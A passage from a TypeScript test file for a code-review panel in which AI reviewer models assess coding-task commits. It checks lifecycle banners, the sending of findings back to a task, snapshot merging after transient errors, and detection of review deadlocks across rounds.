    // 2. Changes requested -> click Send back to task -> Sent back to task + Sent back ✓
    const r1Done = makeRun({ id: "r1", status: "completed", verdict: "changes_requested", commitSha: "b95258d1111" });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r1Done, history: [r1Done], headSha: "b95258d1111", stale: false }),
      });
    });
    await flush();
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Changes requested · Round 1");

    const r1SentBack = { ...r1Done, sentBackAt: "2026-12-08T10:15:00Z", sentBackCommit: "b95258d1111" };
    click(byTestId(container, "review-lifecycle-send-back-btn"));
    await flush();
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Changes requested · Round 1");
    await act(async () => {
      stream.push({ type: "status", reviewId: "r1", status: "completed", run: r1SentBack });
    });
    await flush();

    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Sent back to task");
    expect(byTestId(container, "review-lifecycle-detail").textContent).toBe("Sent back to task — no new commits yet");
    expect(byTestId(container, "review-round-trail").textContent).toContain("R1 Changes requested");
    expect(byTestId(container, "review-round-trail").textContent).toContain("Sent back");
    const handoffBtn = byTestId(container, "review-send-findings-btn");
    expect(handoffBtn.textContent).toBe("Sent back ✓");
    expect(handoffBtn.disabled).toBe(true);

    // 3. Fixes committed (HEAD moved ahead) -> Fixes ready banner with 'Review fixes' primary CTA,
    //    old send-back button removed, and old Round 1 findings collapsed into superseded disclosure
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "d4445556666", stale: true }),
      });
    });
    await flush();
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("fixes_ready");
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Fixes ready");
    expect(byTestId(container, "review-lifecycle-detail").textContent).toBe("Task committed fixes since Round 1 (b95258d → d444555)");
    expect(byTestId(container, "review-stale-rerun-btn").textContent).toBe("Review fixes");
    expect(byTestId(container, "review-run-btn").textContent).toBe("Review fixes");
    expect(byTestIdOptional(container, "review-send-findings-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    const supersededDetails = byTestId(container, "review-superseded-details");
    expect(supersededDetails.textContent).toContain("Previous round (Round 1 — superseded)");
    expect(supersededDetails.hasAttribute("open")).toBe(false);

    // 4. Re-reviewing · Round 2
    const r2Running = makeRun({ id: "r2", status: "running", verdict: null, findings: [], commitSha: "d4445556666" });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r2Running, history: [r2Running, r1SentBack], headSha: "d4445556666", stale: false }),
      });
    });
    await flush();
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Re-reviewing · Round 2");
    expect(byTestId(container, "review-round-trail").textContent).toContain("R2 Re-reviewing");

    // 5. Approved · Round 2
    const r2Approved = makeRun({ id: "r2", status: "completed", verdict: "approve", findings: [], commitSha: "d4445556666" });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r2Approved, history: [r2Approved, r1SentBack], headSha: "d4445556666", stale: false }),
      });
    });
    await flush();
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Approved · Round 2");
    expect(byTestId(container, "review-lifecycle-detail").textContent).toBe("up to date with d444555");
    expect(byTestId(container, "review-round-trail").textContent).toContain("R2 Approved");
    stream.close();
  });

  it("auto-refreshes when task turn finishes after send-back and handles both fixes-ready and replied-with-no-commits outcomes", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const r1SentBack = makeRun({
      id: "r1",
      status: "completed",
      verdict: "changes_requested",
      commitSha: "b95258d1111",
      sentBackAt: "2026-12-08T10:15:00Z",
      sentBackCommit: "b95258d1111",
    });
    const getReviewSpy = vi.spyOn(reviewTransport, "getTaskReview")
      .mockResolvedValueOnce(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }))
      .mockResolvedValueOnce(makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    const onSendFindings = vi.fn();

    // Start with task running after send-back -> outcome (a)
    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1, running: true })}
        availableModels={SAMPLE_MODELS}
        onSendFindings={onSendFindings}
      />,
    );
    await flush();
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Sent back to task — working on fixes…");

    // Task finishes turn (running: true -> false) with NO new commits -> auto-refreshes getTaskReview and shows outcome (c)
    act(() => {
      root!.render(
        <TaskReviewPanel
          project="meridian"
          session="sess-1"
          task={makeTask({ commits: 1, running: false })}
          availableModels={SAMPLE_MODELS}
          onSendFindings={onSendFindings}
        />,
      );
    });
    await flush();

    expect(getReviewSpy).toHaveBeenCalledTimes(2);
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("replied_no_commits");
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Task replied (no new commits)");
    expect(byTestId(container, "review-lifecycle-detail").textContent).toBe("Check the task reply against the open findings.");
    expect(byTestId(container, "review-stale-rerun-btn").textContent).toBe("Review updates");
    // Send-back button remains locked as "Sent back ✓" so it cannot be sent twice
    const lockedBtn = byTestId(container, "review-send-findings-btn");
    expect(lockedBtn.textContent).toBe("Sent back ✓");
    expect(lockedBtn.disabled).toBe(true);
    stream.close();
  });

  it("keeps the top primary CTA aligned with the real next step across Changes requested, Sent back, Fixes ready, and Approved", async () => {
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const r1Changes = makeRun({ id: "r1", status: "completed", verdict: "changes_requested", commitSha: "b95258d1111" });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: r1Changes, history: [r1Changes], headSha: "b95258d1111", stale: false }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1 })}
        availableModels={SAMPLE_MODELS}
        onSendFindings={() => {}}
      />,
    );
    await flush();

    // 1) Fresh Changes requested on current HEAD: 'Send findings to task' is single primary in top banner;
    //    both 'Re-review' in controls and the verdict card handoff button are demoted secondary
    const sendPrimary = byTestId(container, "review-lifecycle-send-back-btn");
    expect(sendPrimary.textContent).toBe("Send findings to task");
    expect(sendPrimary.getAttribute("data-prominence")).toBe("primary");
    const runBtn1 = byTestId(container, "review-run-btn");
    expect(runBtn1.getAttribute("data-prominence")).toBe("secondary");
    expect(runBtn1.getAttribute("class") ?? "").not.toContain("project-chat-pr-primary");
    expect(byTestId(container, "review-send-findings-btn").getAttribute("data-prominence")).toBe("secondary");

    // 1b) Stale review WITHOUT send-back guards the send-findings button inside the superseded disclosure
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r1Changes, history: [r1Changes], headSha: "e9998887777", stale: true }),
      });
    });
    await flush();
    expect(byTestId(container, "review-superseded-details")).toBeDefined();
    const staleSendBtn = byTestId(container, "review-send-findings-btn");
    expect(staleSendBtn.disabled).toBe(true);
    expect(staleSendBtn.getAttribute("data-superseded-send")).toBe("true");
    expect(staleSendBtn.textContent).toBe("Outdated commit — re-review first");

    // 2) Sent back to task (waiting on fixes): no prominent Re-review button, 'Sent back ✓' locked
    const r1SentBack = { ...r1Changes, sentBackAt: "2026-12-08T10:15:00Z", sentBackCommit: "b95258d1111" };
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "b95258d1111", stale: false }),
      });
    });
    await flush();
    expect(byTestIdOptional(container, "review-stale-rerun-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    const lockedBannerBtn = byTestId(container, "review-lifecycle-sent-back-btn");
    expect(lockedBannerBtn.textContent).toBe("Sent back ✓");
    expect(lockedBannerBtn.disabled).toBe(true);
    expect(byTestId(container, "review-run-btn").getAttribute("data-prominence")).toBe("secondary");

    // 3) Fixes ready (new commits after send-back): 'Review fixes' is the single prominent primary CTA at the top
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "d4445556666", stale: true }),
      });
    });
    await flush();
    const reviewFixesBtn = byTestId(container, "review-stale-rerun-btn");
    expect(reviewFixesBtn.textContent).toBe("Review fixes");
    expect(reviewFixesBtn.getAttribute("data-prominence")).toBe("primary");
    expect(byTestId(container, "review-run-btn").getAttribute("data-prominence")).toBe("secondary");

    // 4) Approved on current HEAD: calm green banner, no primary CTA, 'Re-review' demoted secondary
    const r2Approved = makeRun({ id: "r2", status: "completed", verdict: "approve", findings: [], commitSha: "d4445556666" });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: r2Approved, history: [r2Approved, r1SentBack], headSha: "d4445556666", stale: false }),
      });
    });
    await flush();
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-tone")).toBe("ok");
    expect(byTestIdOptional(container, "review-stale-rerun-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();
    expect(byTestId(container, "review-run-btn").getAttribute("data-prominence")).toBe("secondary");
    stream.close();
  });

  it("keeps green Approved lifecycle state with diff-unchanged detail when syncedWithBase is true", () => {
    const approvedRun = makeRun({
      id: "r-sync",
      round: 1,
      status: "completed",
      verdict: "approve",
      findings: [],
      commitSha: "aaa11112222",
      diffHash: "deadbeef",
    });
    const snap = makeSnapshot({
      latest: approvedRun,
      history: [approvedRun],
      headSha: "bbb33334444",
      stale: false,
      syncedWithBase: true,
    });
    const lifecycle = describeReviewLifecycle(snap, false);
    expect(lifecycle).toMatchObject({
      stage: "approved",
      tone: "ok",
      title: "Approved · Round 1",
      detail: "Diff unchanged · HEAD bbb3333",
      commitSha: "aaa1111",
      showRerun: false,
      superseded: false,
    });

    // Status stream events for the same synced run must not flip stale back to true.
    const afterStatus = applyReviewStreamEvent(snap, {
      type: "status",
      reviewId: approvedRun.id,
      status: "completed",
      run: approvedRun,
    });
    expect(afterStatus?.stale).toBe(false);
    expect(afterStatus?.syncedWithBase).toBe(true);
  });

  it("renders human-readable names in the review model picker, author note, and run history instead of raw IDs", async () => {
    const rawModels: ProjectChatModel[] = [
      { id: "claude:claude-opus-5-5", label: "Claude · claude-opus-5-5" },
      { id: "codex:gpt-6.2-sol", label: "Codex · gpt-6.2-sol" },
      { id: "antigravity:gemini-4-neon-medium", label: "Antigravity · gemini-4-neon-medium" },
      { id: "grok:grok-4.7", label: "Grok · grok-4.7" },
    ];
    const r2 = makeRun({ id: "r2", round: 2, model: "codex:gpt-6.2-sol", commitSha: "bbb2222", status: "completed", verdict: "approve" });
    const r1 = makeRun({ id: "r1", round: 1, model: "claude:claude-opus-5-5", commitSha: "aaa1111", status: "completed", verdict: "changes_requested" });
    const snap = makeSnapshot({
      latest: r2,
      history: [r2, r1],
      suggestedModel: "codex:gpt-6.2-sol",
      authorModel: "claude:claude-sonnet-5-5",
      headSha: "bbb2222",
      stale: false,
    });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(snap);
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 2 })}
        availableModels={rawModels}
      />,
    );
    await flush();

    const optionLabels = byTestId(container, "review-model-select").options.map((opt) => opt.textContent);
    expect(optionLabels).toEqual([
      "Claude · Opus 5.5",
      "Codex · GPT-6.2 Sol",
      "Antigravity · Gemini 4 Neon (Medium)",
      "Grok 4.7",
    ]);
    expect(byTestId(container, "review-author-note").textContent).toContain("Claude · Sonnet 5.5");
    expect(byTestId(container, "review-author-note").textContent).not.toContain("claude-sonnet-5-5");

    const historyLabels = byTestId(container, "review-history-select").options.map((opt) => opt.textContent);
    expect(historyLabels[0]).toContain("GPT-6.2 Sol");
    expect(historyLabels[1]).toContain("Opus 5.5");
    expect(historyLabels.join(" ")).not.toContain("claude-opus-5-5");
    expect(historyLabels.join(" ")).not.toContain("gpt-6.2-sol");
  });

  it("excludes nit findings from formatFindingsForTask and hides send-back button on nit-only approve/comment reviews", async () => {
    // 1. blocker + warning + nit => blockers & warnings only, renumbered 1..2
    const mixed = makeRun({
      verdict: "changes_requested",
      summary: "Two actionable issues.",
      findings: [
        { severity: "blocker", file: "src/a.ts", line: 10, title: "Null crash", detail: "Guard null." },
        { severity: "nit", file: "src/b.ts", line: 3, title: "Rename foo", detail: "Use bar." },
        { severity: "warning", file: "src/c.ts", line: 22, title: "Missing retry", detail: "Retry once." },
      ],
    });
    const mixedText = formatFindingsForTask(mixed);
    expect(mixedText).toContain("1. [BLOCKER] (src/a.ts:10) Null crash");
    expect(mixedText).toContain("2. [WARNING] (src/c.ts:22) Missing retry");
    expect(mixedText).not.toContain("NIT");
    expect(mixedText).not.toContain("Rename foo");

    // 2. warning + nit => warning only
    const warnAndNit = makeRun({
      verdict: "changes_requested",
      summary: "One warning.",
      findings: [
        { severity: "nit", title: "Spacing", detail: "Trim." },
        { severity: "warning", title: "Edge case", detail: "Handle empty." },
      ],
    });
    const warnText = formatFindingsForTask(warnAndNit);
    expect(warnText).toContain("1. [WARNING] Edge case");
    expect(warnText).not.toContain("Spacing");
    expect(warnText).not.toContain("NIT");

    // 3. changes_requested with zero blockers/warnings (summary-only / nits-only) => summary cleanly, no Findings section, no nits
    const summaryOnly = makeRun({
      verdict: "changes_requested",
      summary: "Please split this PR into two smaller changes.",
      findings: [{ severity: "nit", title: "Minor typo", detail: "Fix spelling." }],
    });
    const summaryText = formatFindingsForTask(summaryOnly);
    expect(summaryText).toContain("Summary: Please split this PR into two smaller changes.");
    expect(summaryText).not.toContain("Findings:");
    expect(summaryText).not.toContain("Minor typo");

    // 4. UI: nit-only approve review shows Minor nits disclosure but NO send-back button
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    const nitOnlyApprove = makeRun({
      id: "r-nit-approve",
      verdict: "approve",
      summary: "Looks good overall.",
      findings: [{ severity: "nit", title: "Prefer const", detail: "Use const instead of let." }],
    });
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: nitOnlyApprove, history: [nitOnlyApprove] }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask()}
        availableModels={SAMPLE_MODELS}
        onSendFindings={() => {}}
      />,
    );
    await flush();

    expect(byTestId(container, "review-nits-details").textContent).toContain("Minor nits (1)");
    expect(byTestId(container, "review-nits-details").textContent).toContain("Prefer const");
    expect(byTestIdOptional(container, "review-send-findings-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();

    // 5. UI: nit-only comment review also hides send-back button
    const nitOnlyComment = makeRun({
      id: "r-nit-comment",
      verdict: "comment",
      summary: "Partial look.",
      findings: [{ severity: "nit", title: "Comment wording", detail: "Clarify." }],
    });
    await act(async () => {
      stream.push({
        type: "snapshot",
        snapshot: makeSnapshot({ latest: nitOnlyComment, history: [nitOnlyComment] }),
      });
    });
    await flush();
    expect(byTestId(container, "review-nits-details").textContent).toContain("Comment wording");
    expect(byTestIdOptional(container, "review-send-findings-btn")).toBeUndefined();
    expect(byTestIdOptional(container, "review-lifecycle-send-back-btn")).toBeUndefined();

    // 6. UI: clicking Send findings to task on a mixed blocker+warning+nit run sends only blocker & warning
    const sentPayloads: string[] = [];
    act(() => root?.unmount());
    root = null;
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: mixed, history: [mixed] }),
    );
    const stream2 = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream2.response);
    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask()}
        availableModels={SAMPLE_MODELS}
        onSendFindings={(text) => { sentPayloads.push(text); }}
      />,
    );
    await flush();
    click(byTestId(container, "review-send-findings-btn"));
    await flush();
    expect(sentPayloads).toHaveLength(1);
    expect(sentPayloads[0]).toContain("[BLOCKER]");
    expect(sentPayloads[0]).toContain("[WARNING]");
    expect(sentPayloads[0]).not.toContain("[NIT]");
    expect(sentPayloads[0]).not.toContain("Rename foo");
    stream.close();
    stream2.close();
  });

  it("never falls back to empty state on transient empty snapshots or refresh errors after send-back", async () => {
    const r1SentBack = makeRun({
      id: "r1",
      round: 1,
      status: "completed",
      verdict: "changes_requested",
      commitSha: "aaa11112222",
      sentBackAt: "2026-12-08T10:15:00Z",
      sentBackCommit: "aaa11112222",
    });
    const prevSnap = makeSnapshot({ latest: r1SentBack, history: [r1SentBack], headSha: "aaa11112222", stale: false });

    // Pure helper preserves prior history if a transient empty snapshot arrives with a newer HEAD
    const merged = mergeReviewSnapshot(prevSnap, makeSnapshot({ latest: null, history: [], headSha: "bbb33334444", stale: false }));
    expect(merged.latest?.id).toBe("r1");
    expect(merged.history).toHaveLength(1);
    expect(merged.headSha).toBe("bbb33334444");
    expect(merged.stale).toBe(true);

    // Pure helper does NOT preserve an unpersisted first review still in 'running' state after Bridge restart
    const runningOnly = makeRun({ id: "r-first-running", round: 1, status: "running", verdict: null, findings: [], commitSha: "aaa11112222" });
    const afterRestartEmpty = mergeReviewSnapshot(
      makeSnapshot({ latest: runningOnly, history: [runningOnly], headSha: "aaa11112222", stale: false }),
      makeSnapshot({ latest: null, history: [], headSha: "bbb33334444", stale: false }),
    );
    expect(afterRestartEmpty.latest).toBeNull();
    expect(afterRestartEmpty.history).toEqual([]);

    // Pure helper drops an unpersisted running Round 2 while keeping completed Round 1
    const r2Running = makeRun({ id: "r2-running", round: 2, status: "running", verdict: null, findings: [], commitSha: "bbb33334444" });
    const afterR2Restart = mergeReviewSnapshot(
      makeSnapshot({ latest: r2Running, history: [r2Running, r1SentBack], headSha: "bbb33334444", stale: false }),
      makeSnapshot({ latest: null, history: [], headSha: "bbb33334444", stale: false }),
    );
    expect(afterR2Restart.latest?.id).toBe("r1");
    expect(afterR2Restart.history.map((r) => r.id)).toEqual(["r1"]);
    expect(afterR2Restart.stale).toBe(true);

    // Component keeps showing Fixes ready even if stream/refresh returns an empty snapshot or rejects
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview")
      .mockResolvedValueOnce(prevSnap)
      .mockRejectedValueOnce(new Error("Bridge restarting"))
      .mockResolvedValueOnce(makeSnapshot({ latest: null, history: [], headSha: "bbb33334444", stale: false }));
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);

    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: 1, running: true })}
        availableModels={SAMPLE_MODELS}
      />,
    );
    await flush();
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Sent back to task — working on fixes…");

    // Task finishes turn -> refresh rejects transiently -> prior review stays visible, never empty!
    act(() => {
      root!.render(
        <TaskReviewPanel
          project="meridian"
          session="sess-1"
          task={makeTask({ commits: 1, running: false })}
          availableModels={SAMPLE_MODELS}
        />,
      );
    });
    await flush();
    expect(byTestIdOptional(container, "review-empty")).toBeUndefined();
    expect(byTestId(container, "review-lifecycle-banner")).toBeDefined();

    // Commit advances -> transient empty snapshot arrives -> prior review preserved as Fixes ready!
    act(() => {
      root!.render(
        <TaskReviewPanel
          project="meridian"
          session="sess-1"
          task={makeTask({ commits: 2, running: false })}
          availableModels={SAMPLE_MODELS}
        />,
      );
    });
    await flush();
    expect(byTestIdOptional(container, "review-empty")).toBeUndefined();
    expect(byTestId(container, "review-lifecycle-banner").getAttribute("data-stage")).toBe("fixes_ready");
    expect(byTestId(container, "review-lifecycle-title").textContent).toBe("Fixes ready");
    stream.close();
  });

  it("applies Send findings to task as strictly one-shot and never refills composer after send, polls, or task switches", async () => {
    drafts.clear();
    storageMap.set("meridian.taskDetailsOpen", "1");
    storageMap.set("meridian.selectedTask", JSON.stringify({ projectKey: "meridian", sessionId: "sess-1" }));

    const r1 = makeRun({
      id: "rev-oneshot",
      round: 1,
      status: "completed",
      verdict: "changes_requested",
      commitSha: "abcdef123456",
      summary: "Fix the race condition.",
      findings: [
        { severity: "blocker", file: "src/app.ts", line: 12, title: "Race on send", detail: "Serialize sends." },
        { severity: "nit", file: "src/app.ts", line: 4, title: "Tiny nit", detail: "Ignore me." },
      ],
    });
    const reviewSnap = makeSnapshot({ latest: r1, history: [r1], headSha: "abcdef123456", stale: false });

    const task1 = makeTask({ id: "sess-1", title: "Task One", commits: 1 });
    const task2 = makeTask({ id: "sess-2", title: "Task Two", commits: 1 });
    const mainRow = makeTask({ id: "main", title: "Project chat", kind: "project-chat", commits: 0, branch: null });

    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(reviewSnap);
    const markSentBackSpy = vi.spyOn(reviewTransport, "markTaskReviewSentBack").mockResolvedValue({
      ok: true,
      run: { ...r1, sentBackAt: "2026-12-08T10:20:00Z", sentBackCommit: "abcdef123456" },
    });
    vi.spyOn(chatClient, "listChatSessions").mockResolvedValue([mainRow, task1, task2]);
    vi.spyOn(chatClient, "fetchChatStatus").mockResolvedValue(makeStatus());

    const reviewStream = createNdjsonStream();
    const chatStreams: ReturnType<typeof createNdjsonStream>[] = [];
    let failNextSend = false;
    const sentPayloads: string[] = [];

    vi.spyOn(httpTransport, "requestBridge").mockImplementation(async (url: string, init?: RequestInit) => {
      if (url.includes("/projects")) {
        return new Response(JSON.stringify([
          { key: "meridian", name: "Meridian", folder: "C:/Dev/Meridian" },
        ]), { status: 200, headers: { "Content-Type": "application/json" } });
      }
      if (url.includes("/project-chat/review/stream")) {
        return reviewStream.response;
      }
      if (url.includes("/project-chat/stream")) {
        const s = createNdjsonStream();
        chatStreams.push(s);
        s.push({
          type: "snapshot",
          messages: [],
          models: SAMPLE_MODELS,
          model: SAMPLE_MODELS[0]!.id,
          turnId: null,
          interrupting: false,
          permission: null,
        } as unknown as TaskReviewStreamEvent);
        return s.response;
      }
      if (url.includes("/project-chat/send")) {
        if (failNextSend) {
          failNextSend = false;
          return new Response(JSON.stringify({ error: "Busy" }), { status: 409 });
        }
        const body = JSON.parse(String(init?.body ?? "{}")) as { text?: string };
        expect(body).toMatchObject({ project: "meridian", session: "sess-1", reviewId: "rev-oneshot" });
        sentPayloads.push(body.text ?? "");
        return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { "Content-Type": "application/json" } });
      }
      return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { "Content-Type": "application/json" } });
    });

    mount(<ProjectChat mode="main" onClose={() => {}} />);
    await flush(6);

    const getComposer = () => findOne(container, (n) => n.tagName === "TEXTAREA" && n.getAttribute("aria-label") === "Message");

    // 1. Click "Send findings to task" -> composer populates with blocker only (no nit!)
    click(byTestId(container, "review-lifecycle-send-back-btn"));
    await flush(4);

    expect(getComposer().value).toContain("Race on send");
    expect(getComposer().value).not.toContain("Tiny nit");
    expect(getComposer().value).not.toContain("NIT");

    // 2. If send fails (409), unsent findings text is restored cleanly
    failNextSend = true;
    const composerForm = findOne(container, (n) => n.tagName === "FORM" && (n.getAttribute("class") ?? "").includes("project-chat-composer"));
    fireReactProp(composerForm, "onSubmit", {});
    await flush(4);
    expect(getComposer().value).toContain("Race on send");
    expect(markSentBackSpy).not.toHaveBeenCalled();

    // 3. Submit again -> succeeds, composer clears and persisted draft is removed
    fireReactProp(composerForm, "onSubmit", {});
    await flush(4);
    expect(sentPayloads).toHaveLength(1);
    expect(sentPayloads[0]).toContain("Race on send");
    expect(sentPayloads[0]).not.toContain("Tiny nit");
    expect(getComposer().value).toBe("");
    expect(drafts.get("meridian\u0000sess-1")).toBeUndefined();
    expect(markSentBackSpy).not.toHaveBeenCalled();

    // 4. Turn events + review status update arrive -> composer stays empty
    const activeStream = chatStreams[chatStreams.length - 1]!;
    await act(async () => {
      activeStream.push({ type: "turn", turnId: "t1", state: "running" } as unknown as TaskReviewStreamEvent);
      activeStream.push({ type: "turn", turnId: "t1", state: "finished" } as unknown as TaskReviewStreamEvent);
    });
    await flush(4);
    expect(getComposer().value).toBe("");

    // 5. Switch to Task Two and switch back to Task One (remounts Conversation) -> composer STILL stays empty!
    const taskTwoBtn = findOne(container, (n) => n.tagName === "BUTTON" && (n.textContent ?? "").includes("Task Two"));
    click(taskTwoBtn);
    await flush(4);
    const taskOneBtn = findOne(container, (n) => n.tagName === "BUTTON" && (n.textContent ?? "").includes("Task One"));
    click(taskOneBtn);
    await flush(4);
    expect(getComposer().value).toBe("");
    expect(drafts.get("meridian\u0000sess-1")).toBeUndefined();

    reviewStream.close();
    for (const s of chatStreams) s.close();
  });
});

describe("Review deadlock detection & stale send-back protection", () => {
  it("detects deadlock on 2+ consecutive changes_requested rounds with overlapping blockers and on Round 3+", () => {
    const r1 = makeRun({
      id: "r1", commitSha: "c1",
      round: 1,
      verdict: "changes_requested",
      findings: [{ severity: "blocker", file: "src/auth.ts", line: 42, title: "Missing legacy token fallback", detail: "Keep legacy token fallback." }],
    });
    expect(detectReviewDeadlock([r1])).toBeNull();

    // Round 2 with an unrelated blocker in another file does not trigger deadlock yet
    const r2Different = makeRun({
      id: "r2-diff", commitSha: "c2",
      round: 2,
      verdict: "changes_requested",
      findings: [{ severity: "blocker", file: "src/search.ts", line: 15, title: "Unescaped SQL filter", detail: "Parameterize query." }],
    });
    expect(detectReviewDeadlock([r2Different, r1])).toBeNull();

    // Line proximity and a shared file do not prove the new trigger repeats the earlier one.
    expect(detectReviewDeadlock([{ ...r2Different, findings: [
      { ...r2Different.findings[0]!, file: "src/auth.ts", line: 42 },
    ] }, r1])).toBeNull();

    // Round 2 with an overlapping blocker triggers repeating_blockers deadlock
    const r2Repeat = makeRun({
      id: "r2-repeat", commitSha: "c2",
      round: 2,
      verdict: "changes_requested",
      findings: [{ severity: "blocker", file: "src/auth.ts", line: 44, title: "Legacy token fallback still missing", detail: "Still missing fallback." }],
    });
    const repeatDeadlock = detectReviewDeadlock([r2Repeat, r1]);
    expect(repeatDeadlock).toMatchObject({
      round: 2,
      consecutiveRounds: 2,
      reason: "repeating_blockers",
      overlappingTitles: ["Legacy token fallback still missing"],
    });

    // Round 3+ still changes_requested triggers deadlock when 3 consecutive changes_requested rounds occurred
    const r3 = makeRun({
      id: "r3", commitSha: "c3",
      round: 3,
      verdict: "changes_requested",
      findings: [{ severity: "blocker", file: "src/other.ts", line: 8, title: "Different blocker wording", detail: "Different detail." }],
    });
    expect(detectReviewDeadlock([r3, r2Different, r1])).toMatchObject({
      round: 3,
      consecutiveRounds: 3,
      reason: "repeated_rounds",
    });

    // Round 3 after failed/canceled runs is NOT a deadlock (only 1 completed changes_requested round)
    const r1Failed = makeRun({ id: "r1-fail", commitSha: "c1", round: 1, status: "failed", verdict: null, findings: [] });
    const r2Canceled = makeRun({ id: "r2-cancel", commitSha: "c2", round: 2, status: "canceled", verdict: null, findings: [] });
    expect(detectReviewDeadlock([r3, r2Canceled, r1Failed])).toBeNull();

    // Round 3 after an approved Round 2 is NOT a deadlock (consecutive streak reset)
    const r2Approved = makeRun({ id: "r2-ok", commitSha: "c2", round: 2, verdict: "approve", findings: [] });
    expect(detectReviewDeadlock([r3, r2Approved, r1])).toBeNull();

    // Approved Round 3 clears deadlock
    const r3Approved = makeRun({ id: "r3-ok", commitSha: "c3", round: 3, verdict: "approve", findings: [] });
    expect(detectReviewDeadlock([r3Approved, r2Repeat, r1])).toBeNull();
  });

  const endpointBlocker = (detail: string) =>
    [{ severity: "blocker" as const, file: "src/auth.ts", line: 20, title: "Restore deleted legacy endpoint", detail }];
  const repeatR1 = () => makeRun({
    id: "r1", round: 1, commitSha: "aaa11112222", verdict: "changes_requested",
    sentBackAt: "2026-12-08T10:00:00Z", findings: endpointBlocker("Endpoint was removed."),
  });
  const repeatR2 = (extra: Partial<TaskReviewRun> = {}) => makeRun({
    id: "r2", round: 2, commitSha: "bbb33334444", verdict: "changes_requested",
    findings: endpointBlocker("Still removed."), ...extra,
  });
  // The panel says what to do next nowhere itself: the card at the top of Details does, from what the panel
  // reports (`onLiveChange`). `advised()` is the shared rule on that report, as Details asks it.
  let roundsLive: LiveReview | null = null;
  const advised = () => roundsLive ? recommendForTask({
    commits: roundsLive.latestRun?.round ?? 1, lane: roundsLive.lane, reviewerAvailable: roundsLive.reviewerAvailable, sendAvailable: true,
    repliedAfterSendBack: roundsLive.repliedAfterSendBack, review: roundsLive.summary, evidence: roundsLive.evidence,
  }) : null;
  async function mountRounds(history: TaskReviewRun[], sent: string[] = []) {
    roundsLive = null;
    vi.spyOn(reviewTransport, "getReviewSettings").mockResolvedValue(DEFAULT_SETTINGS);
    vi.spyOn(reviewTransport, "getTaskReview").mockResolvedValue(
      makeSnapshot({ latest: history[0]!, history, headSha: history[0]!.commitSha, stale: false }),
    );
    const stream = createNdjsonStream();
    vi.spyOn(httpTransport, "requestBridge").mockResolvedValue(stream.response);
    mount(
      <TaskReviewPanel
        project="meridian"
        session="sess-1"
        task={makeTask({ commits: history.length })}
        availableModels={SAMPLE_MODELS}
